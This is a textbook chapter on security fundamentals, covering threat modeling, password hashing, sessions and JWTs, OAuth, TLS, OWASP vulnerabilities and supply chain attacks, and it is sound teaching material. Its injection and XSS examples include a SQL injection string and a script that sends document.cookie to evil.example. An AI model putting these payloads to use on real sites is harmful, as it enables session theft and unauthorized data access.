---
title: "Security fundamentals"
description: "Threat modeling, authentication and authorization, password hashing, sessions and tokens, OAuth and OIDC, cryptography, TLS, OWASP basics and supply chain."
reviewed: "2026-12-13"
---

# Security fundamentals

## Where this fits

Most of this book is about making software do what it should. Security is about making sure it does nothing else, even when someone is actively trying to make it. That changes the question you ask of code. A normal test asks "does this work for the inputs I expect?" A security review asks "what is the worst input anyone could send, and what happens then?"

This chapter gives the working knowledge every engineer needs: how to think about threats, how login and permissions really work, what the cryptographic tools do and do not promise, and the handful of web vulnerabilities behind most real breaches. It connects to several other chapters. The mechanics of the TLS handshake are in [HTTP and TLS](../concurrency-networking/http-and-tls). Idempotency and rate limiting, which double as defenses, are in [System design fundamentals](../system-design/fundamentals#rate-limiting). The newest class of injection attack, against language models, is in [Evaluating agents, safety and prompt injection](../agents/evaluation-and-safety).

Three ideas run through everything below:

1. **Never trust input.** Anything that crosses into your system from outside is data controlled by a possible attacker: form fields, headers, file names, a web page your server fetched, the output of a model.
2. **Keep data and instructions apart.** Most injection attacks work by getting data interpreted as code.
3. **Assume a layer will fail.** Design so that one mistake does not hand over everything. This is called defense in depth.

## Threat modeling

Security work without a model of the threat is guesswork. You end up encrypting things nobody wants while leaving the admin panel open. **Threat modeling** is the habit of answering four questions before and while building:

1. **What are we building?** Draw the components and the data that flows between them.
2. **What can go wrong?**
3. **What are we going to do about it?**
4. **Did we do a good enough job?**

For threats to the people in a training set, as opposed to the system itself, see [Privacy in machine learning](../ml/privacy#threat-models-who-sees-what).

### Assets, attackers and trust boundaries

Start with what is worth protecting (the **assets**: user data, money, credentials, the ability to run code) and who might want it (a curious user, a criminal after card numbers, a malicious insider, an automated bot scanning the whole internet).

Then mark the **trust boundaries** on the diagram: every line where data passes from something less trusted to something more trusted. Browser to server. Server to database. Your service to a third-party API. A document into a model's prompt. Almost every vulnerability lives on a trust boundary, at a place where data crossed and was believed without being checked.

### STRIDE

For question 2, a checklist helps you look at each component from six angles. **STRIDE** names six kinds of threat. Each one is the violation of a property you want.

| Threat | Meaning | Property it breaks | Typical defense |
|---|---|---|---|
| **S**poofing | Pretending to be someone else | Authentication | Strong login, signatures |
| **T**ampering | Changing data or code | Integrity | Hashes, MACs, signatures, access control |
| **R**epudiation | Denying an action was taken | Accountability | Audit logs |
| **I**nformation disclosure | Reading data one should not | Confidentiality | Encryption, access control |
| **D**enial of service | Making the system unavailable | Availability | Rate limits, quotas, redundancy |
| **E**levation of privilege | Gaining rights one should not have | Authorization | Least privilege, input validation |

For question 3, each threat gets one of four responses: fix it, reduce it, move it to someone else (use a payment processor so that card numbers never touch your servers), or accept it knowingly. Security is risk management. The goal is to make an attack cost more than it is worth, not to reach a perfect state.

## Authentication and authorization

Two words that sound alike and mean different things:

- **Authentication** answers "who are you?" It establishes identity.
- **Authorization** answers "what are you allowed to do?" It checks permission.

They fail in different ways. Broken authentication lets an attacker become another user. Broken authorization lets a correctly logged-in user do something they should not. The second is more common and easier to miss, because every test that logs in as the right user and sees the right page still passes.

In HTTP the two failures have their own status codes, with confusing names: `401 Unauthorized` means "I do not know who you are", and `403 Forbidden` means "I know who you are and the answer is no".

### Authentication factors

Identity is proved with one or more **factors**:

| Factor | Examples | Weakness |
|---|---|---|
| Something you know | Password, PIN | Guessed, reused, phished |
| Something you have | Phone, hardware security key | Lost or stolen |
| Something you are | Fingerprint, face | Cannot be changed if copied |

**Multi-factor authentication (MFA)** requires factors of different kinds, so that a stolen password alone is not enough. The factors are not equally strong. Codes sent by SMS can be intercepted or phished. **Passkeys** and hardware keys (the WebAuthn standard) use a key pair bound to the real site's domain, so a look-alike phishing site gets nothing it can reuse.

### Authorization models

- **Role-based access control (RBAC).** Users have roles (admin, editor, viewer) and roles have permissions. Simple and easy to audit.
- **Attribute-based access control (ABAC).** Rules over attributes of the user, the resource and the context: "a doctor may read a record if they are assigned to that patient".

Whatever the model, three rules decide whether it works:

1. **Check on the server, on every request.** Hiding a button in the user interface is not access control. Anyone can send the request by hand.
2. **Check the object, not only the action.** It is not enough that the user may "view invoices". They must be allowed to view **this** invoice.
3. **Deny by default.** A new endpoint should be closed until someone grants access.

The second rule is the most frequently broken. A page at `/invoices/1041` that returns the invoice to any logged-in user lets everyone read every invoice by counting. This flaw is called an **insecure direct object reference**, and broken access control of this kind sits at the top of the OWASP Top 10.

```python
INVOICES = {1041: {"owner": "ada", "total": 300}, 1042: {"owner": "ben", "total": 75}}


def get_invoice_insecure(user, invoice_id):
    return INVOICES.get(invoice_id)                     # authenticated, but never authorized


def get_invoice(user, invoice_id):
    invoice = INVOICES.get(invoice_id)
    if invoice is None or invoice["owner"] != user:     # check THIS object against THIS user
        return None                                     # same answer for "missing" and "not yours"
    return invoice


assert get_invoice_insecure("ada", 1042) == {"owner": "ben", "total": 75}     # Ada reads Ben's invoice
assert get_invoice("ada", 1042) is None
assert get_invoice("ada", 1041) == {"owner": "ada", "total": 300}
```

Returning the same response for "does not exist" and "not yours" avoids telling an attacker which IDs are real.

## Passwords and hashing

### Never store passwords

A database gets stolen eventually: through an injection bug, a leaked backup, an insider. If it holds passwords in plain text, every account is lost at once, and since people reuse passwords, so are their accounts elsewhere. So a system stores something that lets it **check** a password without knowing it.

That something is the output of a **hash function**: a one-way function that maps any input to a fixed-size value. Easy to compute forward, infeasible to reverse. At login, hash what the user typed and compare it with the stored hash.

### Why a plain hash is not enough

Two attacks defeat `sha256(password)`:

- **Precomputed tables.** The same password always gives the same hash. An attacker hashes a list of a billion common passwords once and then looks up every stolen hash instantly.
- **Speed.** General-purpose hashes such as SHA-256 are designed to be fast. A single GPU computes billions of them per second, so even without a table, guessing is cheap.

Each attack has a specific fix.

**A salt** is a random value generated per user and stored next to the hash. The stored value is `hash(salt + password)`. Two users with the same password now have different hashes, and a precomputed table is useless because it would have to be rebuilt for every salt. The salt is not secret. Its job is to be unique.

**A slow hash** makes each guess expensive. Password hashing functions are deliberately costly and have a tunable **work factor**. If one hash takes 100 ms, a legitimate login barely notices, but an attacker trying a billion guesses needs about three years of compute for a single account.

| Function | Slows attackers by | Notes |
|---|---|---|
| bcrypt | CPU time, set by a cost factor | Long-established. The salt is built into its output. Only the first 72 bytes of the password are used. |
| scrypt | CPU time and memory | Memory cost makes GPUs and custom chips less effective |
| Argon2id | CPU time, memory and parallelism | Winner of the Password Hashing Competition. The current first choice. |
| PBKDF2 | CPU time (iteration count) | Not memory-hard. Used where a standards-approved function is required. |

Memory-hardness matters because an attacker's advantage comes from running thousands of guesses in parallel on cheap hardware. A function that needs tens of megabytes per guess takes that advantage away. The right parameters rise as hardware gets faster. Take them from a maintained source such as the OWASP Password Storage Cheat Sheet, and use an established library. Never write your own.

Python's standard library includes scrypt, which is enough to show the whole scheme:

```python
import hashlib
import hmac
import secrets


def hash_password(password):
    salt = secrets.token_bytes(16)                                  # unique per user, not secret
    digest = hashlib.scrypt(password.encode(), salt=salt, n=2**14, r=8, p=1)
    return salt, digest                                             # store both


def verify_password(password, salt, digest):
    candidate = hashlib.scrypt(password.encode(), salt=salt, n=2**14, r=8, p=1)
    return hmac.compare_digest(candidate, digest)                   # constant-time comparison


salt_1, hash_1 = hash_password("correct horse battery staple")
salt_2, hash_2 = hash_password("correct horse battery staple")
assert hash_1 != hash_2                                             # same password, different salts
assert verify_password("correct horse battery staple", salt_1, hash_1)
assert not verify_password("Tr0ub4dor&3", salt_1, hash_1)
```

`hmac.compare_digest` takes the same time whether the first byte differs or the last. An ordinary `==` can stop at the first difference, and that timing difference can leak how much of a secret was right. Use a constant-time comparison whenever you compare secrets.

### Password policy

Length beats complexity rules. Current guidance, such as NIST's digital identity guidelines, favors long passwords, checks against lists of known-breached passwords, no forced periodic changes, and rate limiting of login attempts. The strongest improvements come from outside the password: a password manager, MFA and passkeys.

## Sessions and tokens

HTTP is stateless. Each request arrives with no memory of the previous one, so after login the server needs a way to recognize the same user again. There are two designs.

### Server-side sessions

At login the server creates a random **session ID**, stores "this ID belongs to user 42" in a session store, and sends the ID to the browser in a cookie. The browser returns the cookie with every request and the server looks it up.

The ID is a meaningless random string. It must be long and unpredictable (at least 128 bits from a cryptographic random generator), because anyone who guesses or steals it **is** that user. Three cookie attributes protect it:

| Attribute | Effect | Defends against |
|---|---|---|
| `HttpOnly` | JavaScript cannot read the cookie | Theft by cross-site scripting |
| `Secure` | Sent only over HTTPS | Eavesdropping on the network |
| `SameSite` | Not sent on requests started by other sites | Cross-site request forgery |

### Signed tokens

The alternative is to put the session data in the token itself and **sign** it. The server needs no session store: it verifies the signature and trusts the contents. The common format is the **JSON Web Token (JWT)**, three base64url-encoded parts joined by dots: a header naming the algorithm, a payload of claims (who the user is, when the token expires), and a signature over the first two.

```python
import base64
import json


def b64url(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def sign_token(claims, key):
    header = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    payload = b64url(json.dumps(claims).encode())
    signature = b64url(hmac.new(key, header + b"." + payload, hashlib.sha256).digest())
    return b".".join([header, payload, signature])


def verify_token(token, key, now):
    try:
        header, payload, signature = token.split(b".")
    except ValueError:
        return None
    expected = b64url(hmac.new(key, header + b"." + payload, hashlib.sha256).digest())
    if not hmac.compare_digest(signature, expected):
        return None                                        # forged or altered
    claims = json.loads(base64.urlsafe_b64decode(payload + b"=" * (-len(payload) % 4)))
    if claims["exp"] <= now:
        return None                                        # expired
    return claims


SERVER_KEY = secrets.token_bytes(32)
token = sign_token({"sub": "ada", "role": "viewer", "exp": 1000}, SERVER_KEY)
assert verify_token(token, SERVER_KEY, now=500) == {"sub": "ada", "role": "viewer", "exp": 1000}
assert verify_token(token, SERVER_KEY, now=1000) is None                   # expired

# The payload is readable by anyone: it is encoded, not encrypted.
readable = token.split(b".")[1]
assert b"ada" in base64.urlsafe_b64decode(readable + b"=" * (-len(readable) % 4))

# An attacker edits the payload to become admin. The signature no longer matches.
forged_payload = b64url(json.dumps({"sub": "ada", "role": "admin", "exp": 9999}).encode())
head, _, sig = token.split(b".")
assert verify_token(b".".join([head, forged_payload, sig]), SERVER_KEY, now=500) is None
```

The code is for understanding. In production use a maintained JWT library, and note what even this small version gets right: the verifier fixes the algorithm itself and ignores what the header claims. Real JWT vulnerabilities have come from libraries that trusted the header, including accepting `"alg": "none"`.

### Choosing between them

| | Server-side session | Signed token (JWT) |
|---|---|---|
| Server state | A session store lookup per request | None |
| Revocation | Delete the session: immediate | Hard. Valid until it expires. |
| Size | A short ID | Hundreds of bytes on every request |
| Contents | Hidden on the server | Readable by the holder |
| Fits | A web app with its own backend | Many services that must verify without a shared store |

Revocation is the real cost of tokens. A stolen JWT works until it expires and "log out everywhere" has nothing to delete. The standard answer is two tokens: a short-lived **access token** (minutes) that services verify without any lookup, and a longer-lived **refresh token** that is stored server-side, can be revoked, and is exchanged for new access tokens.

A token sent in an `Authorization: Bearer` header is a **bearer token**: whoever holds it can use it, like cash. That is why tokens must travel only over TLS, stay out of URLs and logs, and be short-lived.

## OAuth 2.0 and OpenID Connect

### The problem OAuth solves

A calendar app wants to read your contacts from another service. The bad solution is to give the app your password for that service: it could then do anything as you, forever, and you could only stop it by changing your password. **OAuth 2.0** is a protocol for **delegated authorization**. You approve a limited request at the service itself, and the app receives a token that grants only what you approved and can be revoked on its own.

Four roles take part:

| Role | Who it is |
|---|---|
| Resource owner | You, the user |
| Client | The app that wants access |
| Authorization server | The service that logs you in and issues tokens |
| Resource server | The API that holds your data and accepts the tokens |

The permission being requested is expressed as **scopes**, such as `contacts.read`.

### The authorization code flow

<figure>
<svg viewBox="0 0 440 338" width="440" role="img" aria-label="Sequence diagram of the OAuth authorization code flow between browser, app, authorization server and API">
  <defs><marker id="ah-oauth" markerWidth="8" markerHeight="8" refX="7" refY="4" orient="auto"><path d="M0 0 L8 4 L0 8 z" fill="currentColor"/></marker></defs>
  <g fill="none" stroke="currentColor" stroke-width="1.5">
    <rect x="7.0" y="14" width="96.0" height="32" rx="4"/>
    <rect x="117.0" y="14" width="96.0" height="32" rx="4"/>
    <rect x="227.0" y="14" width="96.0" height="32" rx="4"/>
    <rect x="337.0" y="14" width="96.0" height="32" rx="4"/>
    <path d="M55.0 76 L162.0 76" marker-end="url(#ah-oauth)"/>
    <path d="M165.0 110 L58.0 110" stroke-dasharray="5 4" marker-end="url(#ah-oauth)"/>
    <path d="M55.0 144 L272.0 144" marker-end="url(#ah-oauth)"/>
    <path d="M275.0 178 L58.0 178" stroke-dasharray="5 4" marker-end="url(#ah-oauth)"/>
    <path d="M55.0 212 L162.0 212" marker-end="url(#ah-oauth)"/>
    <path d="M165.0 246 L272.0 246" marker-end="url(#ah-oauth)"/>
    <path d="M275.0 280 L168.0 280" stroke-dasharray="5 4" marker-end="url(#ah-oauth)"/>
    <path d="M165.0 314 L382.0 314" marker-end="url(#ah-oauth)"/>
    <path d="M55.0 46 L55.0 330" stroke-dasharray="3 4" stroke-opacity="0.5"/>
    <path d="M165.0 46 L165.0 330" stroke-dasharray="3 4" stroke-opacity="0.5"/>
    <path d="M275.0 46 L275.0 330" stroke-dasharray="3 4" stroke-opacity="0.5"/>
    <path d="M385.0 46 L385.0 330" stroke-dasharray="3 4" stroke-opacity="0.5"/>
  </g>
  <g fill="currentColor" font-family="ui-sans-serif, system-ui, sans-serif" font-size="13" text-anchor="middle">
    <text x="55.0" y="34.5">Browser</text>
    <text x="165.0" y="34.5">App (client)</text>
    <text x="275.0" y="34.5">Auth server</text>
    <text x="385.0" y="34.5">API</text>
    <text x="110.0" y="70" text-anchor="middle" font-size="12">1 click Sign in</text>
    <text x="110.0" y="104" text-anchor="middle" font-size="12">2 redirect, with state</text>
    <text x="165.0" y="138" text-anchor="middle" font-size="12">3 log in and consent</text>
    <text x="165.0" y="172" text-anchor="middle" font-size="12">4 redirect with code</text>
    <text x="110.0" y="206" text-anchor="middle" font-size="12">5 code, state</text>
    <text x="220.0" y="240" text-anchor="middle" font-size="12">6 code + verifier</text>
    <text x="220.0" y="274" text-anchor="middle" font-size="12">7 tokens</text>
    <text x="275.0" y="308" text-anchor="middle" font-size="12">8 call with access token</text>
  </g>
</svg>
<figcaption>The authorization code flow with PKCE. The password is typed only at the authorization server. The app receives a short-lived code through the browser and trades it for tokens over a direct connection.</figcaption>
</figure>

1. You click "Sign in" in the app.
2. The app redirects your browser to the authorization server with its client ID, the scopes it wants, a redirect URI, a random `state` value and a PKCE challenge.
3. You log in **at the authorization server** and approve the request. The app never sees your password.
4. The authorization server redirects your browser back to the app's redirect URI with a short-lived, single-use **authorization code** and the same `state`.
5. The app checks that `state` matches what it sent.
6. The app's backend sends the code, with the PKCE verifier, directly to the authorization server.
7. The authorization server returns an access token and usually a refresh token.
8. The app calls the API with the access token.

Why the detour through a code? The redirects in steps 2 and 4 pass through the browser, where URLs end up in history, logs and referrer headers. The code that travels there is useless alone and expires in moments. The tokens travel only in step 7, over a direct connection between two servers.

Each parameter blocks a specific attack:

- **`state`** ties the response to the request the app started. Without it, an attacker can trick your browser into completing a flow the attacker began, logging you into the attacker's account. It is a defense against cross-site request forgery.
- **Exact redirect URI matching** stops the authorization server from sending the code to an address the attacker controls.
- **PKCE** (Proof Key for Code Exchange) protects the code itself. The app invents a random secret, the **verifier**, and sends only its hash, the **challenge**, in step 2. In step 6 it sends the verifier. The server hashes it and compares. Someone who intercepts the code cannot redeem it without the verifier, which never left the app.

```python
def pkce_pair():
    verifier = secrets.token_urlsafe(32)
    challenge = b64url(hashlib.sha256(verifier.encode()).digest()).decode()
    return verifier, challenge


def server_accepts(verifier, stored_challenge):
    recomputed = b64url(hashlib.sha256(verifier.encode()).digest()).decode()
    return hmac.compare_digest(recomputed, stored_challenge)


verifier, challenge = pkce_pair()
assert server_accepts(verifier, challenge)
assert not server_accepts("a-guess-by-someone-who-stole-only-the-code", challenge)
```

PKCE was designed for mobile and single-page apps, which cannot keep a client secret. Current best practice is to use it for every client.

Two other flows are worth knowing. The **client credentials** flow is for one service calling another with no user involved: the service presents its own ID and secret and gets a token. The older **implicit** flow returned tokens directly in the redirect URL. It is now discouraged, and the authorization code flow with PKCE replaces it.

### OpenID Connect

OAuth answers "may this app access that API?" It says nothing standard about **who the user is**, and using a bare access token as proof of login has led to real vulnerabilities. **OpenID Connect (OIDC)** is a thin layer on top of OAuth that adds authentication. When the app requests the `openid` scope, the token response also contains an **ID token**: a signed JWT stating who the user is (`sub`), who issued it (`iss`), which app it is for (`aud`) and when it expires.

"Sign in with Google" and its relatives are OIDC. The division of labor is easy to remember:

- The **ID token** is for the client. It proves who logged in. Do not send it to APIs.
- The **access token** is for the resource server. It grants access. The client should treat it as opaque.

A client must verify the ID token's signature, issuer, audience and expiry before believing it.

## Cryptography you will actually use

Cryptography provides a small set of tools with precise guarantees. Most failures come from using the wrong tool or assembling the right ones badly, not from broken mathematics.

**The first rule: do not design your own cryptography, and do not implement the primitives yourself.** Use well-reviewed, high-level libraries and standard protocols.

The math behind each of these tools is worked through in [Number theory and cryptography](../math/number-theory-and-cryptography).

### What each tool guarantees

| Tool | Guarantee | Keys | Examples |
|---|---|---|---|
| Hash | A fingerprint of data. Any change changes it. | None | SHA-256 |
| MAC | Integrity and authenticity, between parties who share a key | One shared key | HMAC-SHA-256 |
| Symmetric encryption | Confidentiality (and integrity, if authenticated) | One shared key | AES-GCM, ChaCha20-Poly1305 |
| Asymmetric encryption | Anyone can encrypt, only the key owner can decrypt | Public and private | RSA |
| Digital signature | Anyone can verify, only the key owner can sign | Public and private | Ed25519, ECDSA, RSA |
| Key exchange | Two parties agree on a secret over an open channel | Temporary pairs | Diffie-Hellman |

Three confusions to avoid:

- **Encoding is not encryption.** Base64 is a reversible format with no key. Anyone can decode it.
- **Hashing is not encryption.** A hash cannot be reversed, even by you. It checks data. It does not hide data you need back.
- **Encryption is not integrity.** Plain encryption hides content but may not detect tampering. Use an **authenticated** mode (the AEAD ciphers in the table), which does both.

### Symmetric and asymmetric

**Symmetric** cryptography uses one key for both directions. It is fast, and it handles all bulk data. Its problem is distribution: both sides need the same key, and you cannot send a key over a channel you do not yet trust.

**Asymmetric** cryptography uses a key pair. The **public key** can be given to anyone. The **private key** never leaves its owner. What one does, only the other can undo. This solves distribution, since public keys need no secrecy, but it is orders of magnitude slower.

So real systems use both. Asymmetric operations establish a shared secret and prove identity. Symmetric encryption then protects the data. This **hybrid** pattern is how TLS, SSH and encrypted messaging all work.

### Signatures and MACs

<figure>
<svg viewBox="0 0 440 226" width="440" role="img" aria-label="Sender hashes a message and signs the hash with a private key; receiver hashes the message and verifies the signature with the public key">
  <defs><marker id="ah-signature" markerWidth="8" markerHeight="8" refX="7" refY="4" orient="auto"><path d="M0 0 L8 4 L0 8 z" fill="currentColor"/></marker></defs>
  <g fill="none" stroke="currentColor" stroke-width="1.5">
    <rect x="10" y="20" width="110" height="36" rx="4"/>
    <rect x="165" y="20" width="110" height="36" rx="4"/>
    <rect x="320" y="14" width="110" height="48" rx="4" fill="currentColor" fill-opacity="0.08"/>
    <rect x="320" y="150" width="110" height="48" rx="4" fill="currentColor" fill-opacity="0.08"/>
    <rect x="10" y="156" width="110" height="36" rx="4"/>
    <rect x="165" y="156" width="110" height="36" rx="4"/>
    <rect x="165" y="92" width="110" height="34" rx="4" stroke-dasharray="5 4"/>
    <path d="M120 38 L163 38" marker-end="url(#ah-signature)"/>
    <path d="M275 38 L318 38" marker-end="url(#ah-signature)"/>
    <path d="M375 62 L277 100" marker-end="url(#ah-signature)"/>
    <path d="M120 174 L163 174" marker-end="url(#ah-signature)"/>
    <path d="M275 174 L318 174" marker-end="url(#ah-signature)"/>
    <path d="M277 118 L372 148" marker-end="url(#ah-signature)"/>
  </g>
  <g fill="currentColor" font-family="ui-sans-serif, system-ui, sans-serif" font-size="13" text-anchor="middle">
    <text x="65.0" y="42.5">Message</text>
    <text x="220.0" y="42.5">Hash</text>
    <text x="375.0" y="34.5" font-weight="600">Sign</text>
    <text x="375.0" y="50.5" font-size="12">private key</text>
    <text x="375.0" y="170.5" font-weight="600">Verify</text>
    <text x="375.0" y="186.5" font-size="12">public key</text>
    <text x="65.0" y="178.5">Message</text>
    <text x="220.0" y="178.5">Hash</text>
    <text x="220.0" y="113.5">Signature</text>
    <text x="10" y="12" text-anchor="start" font-size="12" font-weight="600">Sender</text>
    <text x="10" y="148" text-anchor="start" font-size="12" font-weight="600">Receiver</text>
    <text x="375" y="216" text-anchor="middle" font-size="12">valid or invalid</text>
  </g>
</svg>
<figcaption>A digital signature. Only the holder of the private key can produce it. Anyone with the public key can check it, and any change to the message makes the check fail.</figcaption>
</figure>

A **digital signature** is made with a private key and checked with the public key. It gives integrity (the message was not changed), authenticity (it came from the key's owner) and **non-repudiation** (the owner cannot plausibly deny it, since nobody else could have made it).

A **MAC** gives integrity and authenticity with a shared key, and is much faster. It cannot give non-repudiation, because both parties hold the same key and either could have produced the tag. Choose a MAC when the same party creates and verifies (a server signing its own session tokens). Choose a signature when verifiers must not be able to forge (software updates, certificates, tokens checked by many services).

### Randomness and keys

Keys, salts, session IDs and tokens must come from a cryptographically secure random generator. In Python that is the `secrets` module. The `random` module is built for simulations and its output can be predicted from a sample.

A cryptographic system is exactly as secure as its keys are well kept. The algorithm is public by design. Everything depends on where keys live, who can read them and how they are rotated, which is the subject of [secrets handling](#secrets-handling) below.

## TLS in one page

**TLS** is the protocol behind HTTPS. It turns an open network connection into a channel with three properties: confidentiality (nobody on the path can read it), integrity (nobody can alter it undetected) and authentication (you are talking to the real server). It is the tools of the previous section assembled into a protocol.

A TLS 1.3 handshake does three things:

1. **Key exchange.** Client and server each create a temporary key pair and run a Diffie-Hellman exchange. Both arrive at the same shared secret without it ever crossing the network.
2. **Authentication.** The server presents a **certificate** and signs the handshake with the matching private key, proving that it holds it.
3. **Switch to symmetric encryption.** Both sides derive session keys from the shared secret and encrypt everything after that with an AEAD cipher.

Because the key-exchange keys are temporary and discarded, recording today's traffic and stealing the server's long-term key next year does not decrypt it. This property is **forward secrecy**.

### Certificates and the chain of trust

Encryption alone is not enough. An attacker in the middle could run a perfectly encrypted session with you while pretending to be your bank. The certificate prevents this. It binds a domain name to a public key and is signed by a **certificate authority (CA)**. That CA's certificate may be signed by another, up to a **root CA** whose certificate ships with your operating system or browser. Your client checks every signature in the chain, checks that the name on the certificate matches the site it asked for, and checks the validity dates.

What TLS does not do: it protects data in transit between two endpoints, and nothing else. It says nothing about whether the server is honest, whether the data is stored safely afterwards, or whether the request was a legitimate one. The usual mistakes are operational: disabling certificate verification to make an error go away, letting certificates expire, and leaving internal service-to-service traffic unencrypted. [HTTP and TLS](../concurrency-networking/http-and-tls) covers the handshake messages and the HTTP layer in detail.

## The OWASP basics

The Open Worldwide Application Security Project (OWASP) publishes the **OWASP Top 10**, a periodically updated list of the most significant web application risks. Four vulnerability classes are worth understanding in depth, because each teaches a different lesson about trust.

### Injection

**Injection** happens when untrusted data is placed into a string that an interpreter then parses as code. The classic case is SQL built by string concatenation:

```python
import sqlite3

users_db = sqlite3.connect(":memory:")
users_db.executescript("""
CREATE TABLE users (name TEXT, secret TEXT);
INSERT INTO users VALUES ('ada', 'ada-private'), ('ben', 'ben-private');
""")


def find_user_vulnerable(name):
    return users_db.execute(f"SELECT name, secret FROM users WHERE name = '{name}'").fetchall()


def find_user_safe(name):
    return users_db.execute("SELECT name, secret FROM users WHERE name = ?", (name,)).fetchall()


attack = "nobody' OR '1'='1"
assert find_user_vulnerable("ada") == [("ada", "ada-private")]      # normal use looks fine
assert len(find_user_vulnerable(attack)) == 2                       # the attacker gets every row
assert find_user_safe(attack) == []                                 # treated as a strange name
```

With the attack string, the vulnerable query becomes `WHERE name = 'nobody' OR '1'='1'`. The quote character in the input ended the string literal, and the rest of the input was read as SQL.

The fix is **parameterized queries**. The query text and the values are sent to the database separately, so a value can never change the structure of the query. This is a real fix and not a filter: there is no clever input that gets around it, because the data is never parsed as SQL at all. Trying to "sanitize" input by removing dangerous characters is the wrong approach, since it is a guessing game the defender eventually loses.

The same flaw appears wherever a string is handed to an interpreter: shell commands (pass arguments as a list, never build a command line), LDAP queries, HTML, and prompts for language models. The general rule is the second idea from the start of this chapter: keep data and instructions in separate channels.

### Cross-site scripting

**Cross-site scripting (XSS)** is injection into a web page. If a site inserts user-supplied text into its HTML without escaping it, an attacker can supply text containing a script tag, and the victim's browser runs that script as if it were part of the site. The script can then act as the victim: read the page, send requests with the victim's cookies, capture keystrokes.

| Kind | Where the payload comes from |
|---|---|
| Stored | Saved on the server (a comment, a profile name) and served to every visitor |
| Reflected | Part of the request (a search term) echoed back in the response |
| DOM-based | Client-side JavaScript writes untrusted data into the page |

The defense is **output encoding for the context**: turn characters that have meaning in HTML into harmless entities at the moment of output.

```python
import html

comment = "<script>fetch('https://evil.example/?c=' + document.cookie)</script>"
unsafe_page = "<p>" + comment + "</p>"
safe_page = "<p>" + html.escape(comment) + "</p>"

assert "<script>" in unsafe_page                      # the browser would run it
assert "<script>" not in safe_page
assert "&lt;script&gt;" in safe_page                  # displayed as text instead
```

In practice:

- **Use a framework that escapes by default** (React, Vue, Jinja2 with autoescape) and be suspicious of every escape hatch, such as `innerHTML`, `dangerouslySetInnerHTML` and `v-html`.
- **Add a Content Security Policy**, a response header telling the browser which script sources are allowed. It limits the damage when an escaping bug slips through.
- **Mark session cookies `HttpOnly`** so that a script cannot simply read them.

### Cross-site request forgery

Browsers attach a site's cookies to every request to that site, including requests triggered by a different site. **Cross-site request forgery (CSRF)** exploits this. You are logged in to your bank. You visit a malicious page containing a hidden form that submits a transfer to the bank. Your browser sends it with your session cookie, and the bank sees a valid, authenticated request.

The attacker never sees your cookie or the response. They do not need to. They only need your browser to send a request that changes something.

Defenses:

- **`SameSite` cookies.** A cookie marked `SameSite=Lax` or `Strict` is not attached to cross-site form submissions. Some browsers, including Chrome, treat cookies as `Lax` when the attribute is missing, but set it explicitly.
- **CSRF tokens.** The server puts a random value in each form and rejects submissions without it. A foreign site cannot read the page, so it cannot know the token.
- **Do not change state on `GET`.** Links and images trigger `GET` requests freely.

APIs authenticated by an `Authorization` header are not exposed to CSRF, because the browser does not attach that header by itself. XSS and CSRF are easy to mix up. XSS runs the attacker's code inside your site. CSRF sends the attacker's request from outside, borrowing your cookies. XSS is the worse of the two: a script running inside the page can read any CSRF token.

### Server-side request forgery

Many applications fetch a URL on the user's behalf: importing an image, previewing a link, calling a webhook. **Server-side request forgery (SSRF)** is when an attacker chooses a URL that points somewhere only the server can reach. The server sits inside the network, behind the firewall, so the attacker borrows its position.

Typical targets are internal admin interfaces, databases without authentication, and the cloud **metadata service**: an address reachable from inside a cloud instance that can return the instance's credentials. An SSRF bug that reaches it can turn "fetch this image" into "take over the cloud account".

Defenses:

- **Allowlist** the destinations the feature really needs, where possible.
- Otherwise **resolve the hostname and reject private, loopback and link-local addresses**, check again after every redirect, and make sure the address you checked is the address you connect to.
- **Isolate the fetcher** in a network segment with no access to internal services.
- **Give the instance few privileges**, so that stolen credentials are worth little.

SSRF is the web-era version of the **confused deputy**: a program with authority is tricked into using that authority for someone else. Keep that phrase in mind for the section on prompt injection below.

### The lesson common to all four

| Vulnerability | Untrusted data was treated as |
|---|---|
| SQL injection | Part of a query |
| XSS | Part of a page's code |
| CSRF | A request the user intended |
| SSRF | A destination safe to connect to |

Each is a trust boundary where something was believed without being checked.

## Secrets handling

A **secret** is anything that grants access: API keys, database passwords, signing keys, tokens. They leak far more often through carelessness than through cryptanalysis.

- **Never commit secrets to version control.** Git keeps history, so deleting the line in a later commit removes nothing ([Git internals](./git-internals) explains why). A secret that was ever pushed must be treated as compromised and **rotated**, meaning replaced with a new one and the old one disabled. Automated scanners watch public repositories for leaked keys, on both sides.
- **Keep secrets out of code, logs, URLs and error messages.** Supply them at run time from the environment or, better, from a **secrets manager** that stores them encrypted, controls who can read them and records every access.
- **Separate secrets per environment.** A development laptop should not hold production credentials.
- **Prefer short-lived credentials.** A token that expires in an hour limits the damage of a leak to an hour. Cloud platforms can issue temporary credentials to workloads based on their identity, so there is no long-lived key to steal.
- **Rotate regularly and make rotation easy.** If changing a key requires a redeploy and a meeting, it will not happen when it is urgent.
- **Encrypt data at rest**, and keep the keys somewhere other than next to the data.

## Least privilege and defense in depth

The **principle of least privilege**: every user, process and credential should have exactly the access its job needs and no more. It does not prevent a breach. It decides how bad the breach is. The distance an attacker can travel from one compromised component is called the **blast radius**, and least privilege is how you shrink it.

Concretely:

- The web application's database account can read and write its own tables. It cannot drop tables or read another service's schema.
- A service that only reads from a storage bucket holds a read-only credential for that one bucket.
- Processes do not run as root. Containers drop the capabilities they do not use.
- Engineers do not have standing production access. They request it for a limited time, and the request is logged.
- A CI job that runs tests has no deployment credentials.

**Defense in depth** is the companion idea. No control is perfect, so use several independent ones, each assuming the others may fail. Parameterized queries stop SQL injection. If one is missed, a low-privilege database account limits what the injection can reach. If data is still stolen, encryption of the most sensitive columns limits its value. And logging means you find out.

Cloud IAM roles, workload identity and VPC layout apply this in practice; see [Deploying software](../system-design/deploying-software#cloud-building-blocks).

## Supply chain security

Very little of the code a modern application runs was written by its own team. A typical project pulls in hundreds of open-source packages, most of them indirectly, through its build tools, base images and CI system. Each is code that runs with your privileges. Attacking a widely used dependency is efficient for an attacker: one compromise reaches every project downstream.

How it happens:

| Attack | How it works |
|---|---|
| Typosquatting | A malicious package is published under a name one typo away from a popular one |
| Dependency confusion | A public package is published with the same name as a company's private one, and the build tool prefers the public copy |
| Account or maintainer takeover | An attacker gains publishing rights to a legitimate package and releases a poisoned version |
| Compromised build system | The source is clean but the build or update pipeline inserts the payload |

